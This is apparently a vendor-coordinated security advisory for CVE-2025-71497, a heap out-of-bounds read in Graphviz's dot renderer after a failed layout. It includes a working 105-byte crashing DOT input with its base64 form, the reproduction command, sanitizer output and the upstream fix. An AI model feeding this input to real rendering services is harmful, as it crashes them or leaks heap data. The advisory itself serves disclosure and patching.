# Graphviz: Heap Out-of-Bounds Read in `init_bb_node()` when Rendering after a Failed Layout

- **Advisory ID:** MCSAID-2025-033
- **CVE ID:** [CVE-2025-71497](https://www.cve.org/CVERecord?id=CVE-2025-71497)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 6.1 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:H)
- **CVSS 4.0:** 6.9 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:L/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Heap out-of-bounds read leading to denial of service and limited information disclosure
- **Current state:** Fix released by vendor in Graphviz 16.1.2
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-125: Out-of-bounds Read](https://cwe.mitre.org/data/definitions/125.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.2 contains a heap out-of-bounds read in the `dot` command. The main loop of `dot` (`cmd/dot/dot.c`) calls `gvLayoutJobs()` followed by `gvRenderJobs()` without checking whether the layout succeeded. When layout fails part-way, some nodes are left without valid layout data, and the renderer's `init_bb_node()` (`lib/common/emit.c`) reads node layout fields beyond the end of the node's record.

A crafted DOT file that places clustered nodes in a `rank=same` subgraph makes the layout fail in this way. The result is a crash of `dot` or the use of out-of-bounds heap contents as node geometry in the generated output.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.2 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.2 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.2 as affected. The fix is in the `dot` command line front end. Applications that call `gvLayoutJobs()` and `gvRenderJobs()` on `libgvc` themselves need to perform the equivalent check in their own code.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` command can make the renderer read heap memory located behind a node's record. This crashes the process when the memory is not accessible (denial of service). Otherwise the values are interpreted as node coordinates and sizes for the bounding box computation, so a limited amount of heap data may leak into the geometry of the generated output. The issue does not write out of bounds.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducer is 105 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

`dot` lays out and renders each input graph in turn:

`cmd/dot/dot.c` ([Graphviz 16.1.1, lines 67–77](https://gitlab.com/graphviz/graphviz/-/blob/16.1.1/cmd/dot/dot.c#L67-L77)):

```c
        while ((G = gvNextInputGraph(Gvc))) {
            if (prev) {
                gvFreeLayout(Gvc, prev);
                agclose(prev);
            }
            gvLayoutJobs(Gvc, G);  /* take layout engine from command line */
            gvRenderJobs(Gvc, G);
            r = agreseterrors();
            rc = MAX(rc,r);
            prev = G;
        }
```

Errors raised during `gvLayoutJobs()` are only collected after `gvRenderJobs()` has run. For the reproducer the layout fails with `install_in_rank, line 1258: ... rank 2 i = 0 an = 0` after two nodes that were listed both in a cluster and in a `rank=same` subgraph have been removed from the cluster. Rendering is attempted regardless and starts by computing bounding boxes:

`lib/common/emit.c` ([Graphviz 16.1.1, lines 4071–4080](https://gitlab.com/graphviz/graphviz/-/blob/16.1.1/lib/common/emit.c#L4071-L4080)):

```c
static void init_bb_node(graph_t *g, node_t *n) {
  edge_t *e;

  ND_bb(n).LL.x = ND_coord(n).x - ND_lw(n);
  ND_bb(n).LL.y = ND_coord(n).y - ND_ht(n) / 2.;
  ND_bb(n).UR.x = ND_coord(n).x + ND_rw(n);
  ND_bb(n).UR.y = ND_coord(n).y + ND_ht(n) / 2.;

  for (e = agfstout(g, n); e; e = agnxtout(g, e))
    init_bb_edge(e);
```

`ND_coord()`, `ND_lw()`, `ND_rw()` and `ND_ht()` access the node's layout record. For a node that the aborted layout left without that record, the accesses go past the end of the 32-byte record the node actually has.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_20.dot`, reported in [#2761](https://gitlab.com/graphviz/graphviz/-/issues/2761)):

```dot
digraph{00[0=0]00[0=0]{subgraph cluster{{c}->A{Act000->4}Act004->0}}{Act000->Act004[0=0]rank=same}pack=0}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_20.dot <<'EOF'
ZGlncmFwaHswMFswPTBdMDBbMD0wXXtzdWJncmFwaCBjbHVzdGVye3tjfS0+QXtBY3QwMDAtPjR9
QWN0MDA0LT4wfX17QWN0MDAwLT5BY3QwMDRbMD0wXXJhbms9c2FtZX1wYWNrPTB9
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_20.dot
```

### ASan output

The out-of-bounds read follows the layout error:

```
Warning: Act000 was already in a rankset, deleted from cluster _cc_0
Warning: Act004 was already in a rankset, deleted from cluster _cc_0
Error: install_in_rank, line 1258: _cc_0 %0 rank 2 i = 0 an = 0
=================================================================
==2019152==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x503000000660 at pc 0x5d60ae2bae47 bp 0x7ffc1932a0c0 sp 0x7ffc1932a0b0
READ of size 8 at 0x503000000660 thread T0
    #0 0x5d60ae2bae46 in init_bb_node /htp/graphviz/graphviz-git/lib/common/emit.c:3815
    #1 0x5d60ae2bae46 in init_bb /htp/graphviz/graphviz-git/lib/common/emit.c:3837
    #2 0x5d60ae2bae46 in gvRenderJobs /htp/graphviz/graphviz-git/lib/common/emit.c:3891
    #3 0x5d60ae13d847 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:73
    #4 0x7cacf322a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #5 0x7cacf322a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #6 0x5d60ae13d604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x503000000660 is located 0 bytes after 32-byte region [0x503000000640,0x503000000660)
allocated by thread T0 here:
    #0 0x7cacf40fd340 in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    #1 0x5d60ae3a8373 in gv_calloc ../../lib/util/alloc.h:36
    #2 0x5d60ae3a8373 in agbindrec /htp/graphviz/graphviz-git/lib/cgraph/rec.c:99
    #3 0x5d60ae3a6f16 in newnode /htp/graphviz/graphviz-git/lib/cgraph/node.c:83
    #4 0x5d60ae3a6f16 in agnode /htp/graphviz/graphviz-git/lib/cgraph/node.c:160
    #5 0x5d60ae3a0681 in appendnode ../../lib/cgraph/grammar.y:406
    #6 0x5d60ae3a1db5 in aagparse ../../lib/cgraph/grammar.y:181
    #7 0x5d60ae3a2fee in agconcat ../../lib/cgraph/grammar.y:644
    #8 0x5d60ae2c53b7 in gvNextInputGraph /htp/graphviz/graphviz-git/lib/common/input.c:533
    #9 0x5d60ae13d866 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:67
    #10 0x7cacf322a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #11 0x7cacf322a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #12 0x5d60ae13d604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-buffer-overflow /htp/graphviz/graphviz-git/lib/common/emit.c:3815 in init_bb_node
==2019152==ABORTING
```

The 32-byte region is the record that `agbindrec()` attached to the node when it was created by `agnode()`; the 8-byte read is located directly behind it.

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix makes `dot` skip rendering when the layout reported an error:

```diff
--- a/cmd/dot/dot.c
+++ b/cmd/dot/dot.c
@@ -68,9 +68,13 @@ int main(int argc, char **argv) {
         agclose(prev);
       }
       gvLayoutJobs(Gvc, G); /* take layout engine from command line */
-      gvRenderJobs(Gvc, G);
       r = agreseterrors();
       rc = MAX(rc, r);
+      if (r == 0) {
+        gvRenderJobs(Gvc, G);
+        r = agreseterrors();
+        rc = MAX(rc, r);
+      }
       prev = G;
     }
   }
```

The 16.1.2 changelog lists it as: "When layout fails, `dot` no longer attempts rendering. Previously this could result in crashes as rendering operated on data structures in inconsistent states. #2761".

- Upstream fix: [`19b33b581f1b`](https://gitlab.com/graphviz/graphviz/-/commit/19b33b581f1b5b5975329fabd260a7f6598cc820) – dot: fix: skip rendering when layout has failed
- Released in [Graphviz 16.1.2](https://gitlab.com/graphviz/graphviz/-/releases/16.1.2) (2026-11-20)

---

## Recommendations

- Upgrade to Graphviz 16.1.2 or later, or backport the upstream fix listed above.
- Applications that use `libgvc` directly should check the result of `gvLayout()`/`gvLayoutJobs()` and the error state (`agreseterrors()`) before calling `gvRender()`/`gvRenderJobs()`, as the fixed `dot` command does, and must not render a graph whose layout failed.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2761)
- 2026-11-20 – Fix committed upstream (`19b33b58`); issue #2761 closed; Graphviz 16.1.2 released with the fix
- 2026-12-17 – CVE-2025-71497 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2761 – AddressSanitizer: heap-buffer-overflow lib/common/emit.c:3815 in init_bb_node](https://gitlab.com/graphviz/graphviz/-/issues/2761)
- Upstream fix: [dot: fix: skip rendering when layout has failed](https://gitlab.com/graphviz/graphviz/-/commit/19b33b581f1b5b5975329fabd260a7f6598cc820)
- Release: [Graphviz 16.1.2](https://gitlab.com/graphviz/graphviz/-/releases/16.1.2)
- CVE record: [CVE-2025-71497](https://www.cve.org/CVERecord?id=CVE-2025-71497)
- VulnCheck advisory: [Graphviz before 16.1.2 Heap-based Out-of-Bounds Read via init_bb_node](https://www.vulncheck.com/advisories/graphviz-before-16.1.2-heap-based-out-of-bounds-read-via-init-bb-node)
- Marlink Cyber Security Advisory: [MCSAID-2025-033](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-033-graphviz-heap-out-of-bounds-read-init-bb-node.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
